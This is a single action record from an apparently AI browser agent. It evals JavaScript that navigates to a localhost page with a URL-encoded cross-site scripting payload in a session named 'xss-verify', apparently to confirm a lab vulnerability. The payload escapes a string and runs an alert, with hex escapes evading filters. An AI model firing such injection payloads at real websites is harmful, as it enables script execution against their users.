# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, use eval to navigate (bypasses load event wait), then check page state","directly_call_identifier":"eval_navigate_payload_url","directly_call_tool_name":"use_browser","directly_call_tool_params":{"js":"location.href='http://127.0.0.1:32778/page?name=%5C%22%3Balert%28%60%5Cx58%5Cx53%5Cx53%60%29%2F%2F'; 'navigating'","op":"eval","session":"xss-verify","timeout":30}}
```

